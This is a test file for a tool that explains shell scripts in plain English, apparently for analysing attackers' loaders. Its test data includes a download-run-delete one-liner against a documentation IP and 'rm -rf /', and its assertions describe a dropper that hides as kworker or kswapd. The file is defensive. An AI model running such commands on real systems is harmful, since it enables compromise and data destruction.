import { describe, it, expect } from "vitest";
import { readFileSync } from "node:fs";
import { describeCommand, explainLines, explainScript, startSession } from "../lib/explain";
import { locateSteps, splitSteps } from "../lib/steps";

// A captured dropper with its server's name replaced. It is text here and
// nothing in these tests runs it.
const LOADER = readFileSync("src/test/fixtures/loader.txt", "utf8");
const notes = (command) => explainLines(command).lines.map((l) => l.note);

describe("locateSteps", () => {
  it("knows the line of every step", () => {
    expect(locateSteps("#!/bin/sh\n\ncd /tmp; id\n  ls")).toEqual([
      { step: "#!/bin/sh", line: 1, endLine: 1 },
      { step: "cd /tmp", line: 3, endLine: 3 },
      { step: "id", line: 3, endLine: 3 },
      { step: "ls", line: 4, endLine: 4 },
    ]);
    expect(locateSteps("echo 'a\nb'\nid")).toEqual([
      { step: "echo 'a\nb'", line: 1, endLine: 2 },
      { step: "id", line: 3, endLine: 3 },
    ]);
  });
  it("joins a line that ends in a backslash, and leaves an escaped ; alone", () => {
    expect(splitSteps("wget \\\n http://203.0.113.5/a; id")).toEqual(["wget \\\n http://203.0.113.5/a", "id"]);
    expect(splitSteps("find / -exec ls {} \\; ; id")).toEqual(["find / -exec ls {} \\;", "id"]);
  });
});

describe("explainLines", () => {
  it("returns the script as it is, line by line", () => {
    const { lines, total } = explainLines(LOADER);
    expect(lines.map((l) => l.text).join("\n")).toBe(LOADER.trimEnd());
    expect(total).toBe(73);
    expect(lines.map((l) => l.number)).toEqual(lines.map((_, i) => i + 1));
  });

  it("puts each note beside the line it is about", () => {
    const at = (n) => explainLines(LOADER).lines[n - 1].note;
    expect(at(1)).toBe("Marks this as a shell script");
    expect(at(3)).toBe("Saves an address on files.example.net as SRV");
    expect(at(5)).toBe("Defines a block of steps called is_le");
    expect(at(10)).toBe("Asks what type of processor the machine has, and saves the answer as arch");
    expect(at(14)).toBe("If arch is x86_64, amd64, x64 or x86-64, sets BIN_NAME to “kworker_u8”");
    expect(at(16)).toBe("If arch starts with armv5, armv5l or armv5te, sets BIN_NAME to “bioset0”");
    expect(at(22)).toBe("Checks whether is_le succeeds; if so, sets BIN_NAME to “ecryptfsd”; otherwise, sets BIN_NAME to “kswapd0”");
    expect(at(29)).toBe("Gives back BIN_NAME as the answer");
    expect(at(33)).toBe("Repeats the steps below for each of 7 paths, starting with /dev/shm");
    expect(at(34)).toBe("Checks whether the path in dir is a folder and it can write to it");
    expect(at(47)).toBe("Joins SRV and BIN_NAME into one address, saved as URL");
    expect(at(54)).toMatch(/^Joins WRITABLE_DIR and BIN_NAME into one path, saved as DST\. The dot in front hides/);
    expect(at(58)).toBe("Downloads a file from files.example.net");
    expect(at(68)).toBe("Finds out where the script's own file is, and saves that as SELF");
    expect(at(70)).toBe("Deletes its own script file");
    expect(at(73)).toBe("Stops the script, reporting success");
  });

  it("explains most of a script that used to have four notes", () => {
    expect(explainScript(LOADER).filter((s) => s.text)).toHaveLength(4);
    expect(explainLines(LOADER).explained).toBeGreaterThanOrEqual(45);
  });

  it("has nothing to say about closers, and about what it cannot read", () => {
    const { lines } = explainLines(LOADER);
    for (const l of lines) if (/^\s*(?:fi|done|esac|\}|)$/.test(l.text)) expect(l.note, `${l.number}`).toBeNull();
    // A byte-order test nobody can be expected to recognise.
    expect(lines[5].note).toBeNull();
  });

  it("marks the lines that do the work, for the folded view", () => {
    const { lines } = explainLines(LOADER);
    expect(lines.filter((l) => l.key).map((l) => l.number)).toEqual([58, 65, 66, 70]);
  });

  it("does not carry a value out of a branch that may not have run", () => {
    const script = 'NAME=a\nif [ -f /x ]; then\nNAME=b\nfi\nwget http://203.0.113.5/$NAME';
    expect(notes(script).at(-1)).toBe("Downloads a file from 203.0.113.5");
    expect(explainScript(script).at(-1).text).toBe("Downloads a file from 203.0.113.5");
  });

  it.each([
    ['if [ "$(id -u)" != "0" ]; then', null],
    ['if [ "$X" = "a" ] && [ -f /b ] || [ -f /c ]; then', null],
    ['if [ $# -lt 1 ]; then', null],
    ['X="${Y%.*}"', null],
    ["X=$((1+2))", null],
    ["for f in *; do", null],
    ["for f in $(ls); do", null],
    ['while read -r line; do', null],
    ["case $(uname -m) in", null],
  ])("says nothing for %s", (line, expected) => {
    expect(notes(`#!/bin/sh\n${line}`)[1]).toBe(expected);
  });

  it.each([
    ['if [ ! -d "/opt/x" ]; then', "Checks whether /opt/x is not a folder"],
    ['if [ "$N" -ge 3 ]; then', "Checks whether N is at least 3"],
    ['if [ -z "$A" ] || [ -z "$B" ]; then', "Checks whether A is empty or B is empty"],
    ["while true; do", "Repeats the steps below until something stops it"],
    ["for a in x86 mips; do", "Repeats the steps below for each of 2 values: x86 and mips"],
    ["COUNT=0", "Sets COUNT to 0"],
    ["OUT=", "Starts with OUT empty"],
    ["ec=$?", "Saves whether the command before it worked as ec"],
    ["exit", "Stops the script"],
    ["break", "Leaves the loop"],
  ])("explains %s", (line, expected) => {
    expect(notes(`#!/bin/sh\n${line}`)[1]).toBe(expected);
  });

  it("drops notes that only repeat the line or say nothing", () => {
    const probe = ["echo __START__", "uname -a", "echo __A__", "id", "echo __B__", "nproc", "echo $((1+1))"].join("\n");
    expect(notes(probe)).toEqual([
      null, "Asks for the system's name, version and processor type", null,
      "Asks which account it is logged in as and what it may do", null, "Counts the processor cores", null,
    ]);
    expect(describeCommand("echo $((1+1)); echo \"$FOO$BAR\"")).toBeNull();
  });

  it("sums up a one-line attack in its one note", () => {
    const { lines, total } = explainLines("cd /tmp; wget http://203.0.113.5/a.sh; chmod +x a.sh; ./a.sh; rm -f a.sh");
    expect(total).toBe(1);
    expect(lines[0]).toMatchObject({ key: true, note: "Downloads a.sh from 203.0.113.5, makes it executable, runs it, then deletes it" });
    expect(notes("uname -a; frobnicate")).toEqual(["Among other things, asks for the system's name, version and processor type"]);
  });

  it("does not show a file's contents, or another language, as shell", () => {
    expect(notes("cat > x.sh << EOF\nrm -rf /\nif true; then\nEOF\nid").slice(1, 4)).toEqual([null, null, null]);
    expect(notes("#!/usr/bin/env python3\nimport os\nid")).toEqual(["Marks this as a Python script", null, null]);
    expect(notes("#!/opt/thing\nid")).toEqual([null, null]);
  });

  it("carries on from the command before it", () => {
    const visit = startSession();
    explainLines("curl -s -o /tmp/l.sh http://203.0.113.5/l.sh", visit);
    expect(explainLines("chmod +x /tmp/l.sh", visit).lines[0].note).toBe("Makes the downloaded file l.sh executable, so it can be run");
  });

  it.each([null, undefined, "", "  \n ", 42])("survives %j", (value) => {
    expect(explainLines(value)).toEqual({ total: 0, explained: 0, lines: [] });
  });

  it("stays quick on what bots paste", () => {
    const started = performance.now();
    for (const text of ["\n".repeat(100_000) + "id", "(".repeat(5000), "f() {\n".repeat(2000), `case $a in\n${"x|".repeat(5000)}y) id`, `echo ${"A".repeat(500_000)}`,
      Array.from({ length: 800 }, (_, i) => `f${i}() {\nid\n}`).join("\n")])
      expect(() => explainLines(text)).not.toThrow();
    expect(performance.now() - started).toBeLessThan(3000);
  });
});
